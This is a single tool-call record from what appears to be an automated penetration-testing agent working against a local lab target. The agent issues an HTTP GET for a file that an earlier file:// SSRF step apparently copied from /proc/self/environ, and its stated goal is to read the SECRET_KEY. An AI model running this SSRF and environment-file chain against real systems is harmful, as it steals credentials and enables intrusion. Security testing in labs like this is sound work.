# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, the file:// SSRF saved /proc/self/environ to /static/uploads/environ - read it to find SECRET_KEY","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"method":"GET","show-request":"yes","timeout":10,"url":"http://127.0.0.1:32794/static/uploads/environ"},"identifier":"read_environ_via_ssrf_upload"}
```

